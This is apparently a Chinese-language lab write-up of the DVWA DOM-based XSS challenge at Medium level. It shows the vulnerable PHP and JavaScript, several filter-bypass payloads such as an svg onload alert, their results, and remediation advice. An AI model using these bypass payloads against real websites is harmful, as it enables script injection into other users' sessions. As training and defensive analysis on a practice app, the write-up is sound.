# DVWA XSS (DOM) Medium

# 环境

http://127.0.0.1/dvwa/vulnerabilities/xss_d/
Security Level: medium（小皮面板部署）

# 请求

GET 提交，payload 拼在 default 参数里：

```http
GET /dvwa/vulnerabilities/xss_d/?default=<payload> HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=medium
```

服务端源码（Medium）：

```php
<?php
// Is there any input?
if ( array_key_exists( "default", $_GET ) && !is_null ($_GET[ 'default' ]) ) {
	$default = $_GET['default'];

	# Do not allow script tags
	if (stripos ($default, "<script") !== false) {
		header ("location: ?default=English");
		exit;
	}
}
?>
```

防护变化：服务端用 `stripos` 检查 default 里是否含 `<script`——**不分大小写**，
命中就直接 302 重定向回 `?default=English`。前端 JS 与 Low 完全相同
（三级共用同一套前端，见下），差异全在服务端。

前端代码
```
<script>
					if (document.location.href.indexOf("default=") >= 0) {
						var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);
						document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");
						document.write("<option value='' disabled='disabled'>----</option>");
					}

					document.write("<option value='English'>English</option>");
					document.write("<option value='French'>French</option>");
					document.write("<option value='Spanish'>Spanish</option>");
					document.write("<option value='German'>German</option>");

</script>
```

# payload
```
<scR<script>ipt>alert(1)</sc</script>Ript>    #大小写和嵌套均被过滤
#→ 反射型 Medium 的招在这里全废：stripos 不分大小写，payload 串里只要出现 <script 字样就触发重定向
<svg/onload=alert(document.domain)>           #图片标签
#→ 绕过成功：不含 script 字样，svg 的 onload 事件执行，弹窗 dvwa
<img src=1 alert(1)>
#→ 注意：alert(1) 裸属性不会执行，img 必须带事件属性（onerror/onload），正确写法 <img src=1 onerror=alert(1)>
```

# 关键响应
```text
含 <script 的 URL  → 302 重定向到 ?default=English，下拉框恢复默认，无弹窗
<svg/onload>       → 弹窗 dvwa
```

判别"被过滤"的方式：提交后 URL 自动变回 `?default=English`，
说明被服务端重定向了——DOM 关没有报错，重定向就是它的"拒绝服务"姿势。

# 总结

- 前端没有任何过滤，只是截取 `default=` 后的全部内容写进 DOM；防护全在服务端：**只拦 `<script` 一个特征**（stripos 不分大小写）。
- 反射型 Medium 的大小写、嵌套双写在 DOM 关全废——因为服务端不删字符串而是**直接重定向**，连大小写变体、拆分拼回都躲不开 stripos 的整串检查。
- 但黑名单依旧只认 script 一个标签：svg/img 事件标签不含 script 字样，原样通过前端拼接执行。
- 根因与 Low 相同：**前端 document.write 原样写 DOM**，服务端的点杀式检查挡不住其他标签。

# 修复建议

1. **前端不用 document.write 拼接（根本修复）**：用服务端渲染选项或 textContent 安全写入。
2. **前端白名单**：JS 里校验 lang 取值，不依赖服务端单点检查——服务端拦不住 # 片段（见 High 关的绕过），前端必须自守。
3. **服务端黑名单升级白名单**：与其拦 `<script`，不如只放行四个合法语言值。
4. **CSP**：`script-src 'self'` 禁内联脚本执行。
5. **事件属性防御**：CSP `script-src` 不含 'unsafe-inline' 时，onerror/onload 内联事件同样被禁。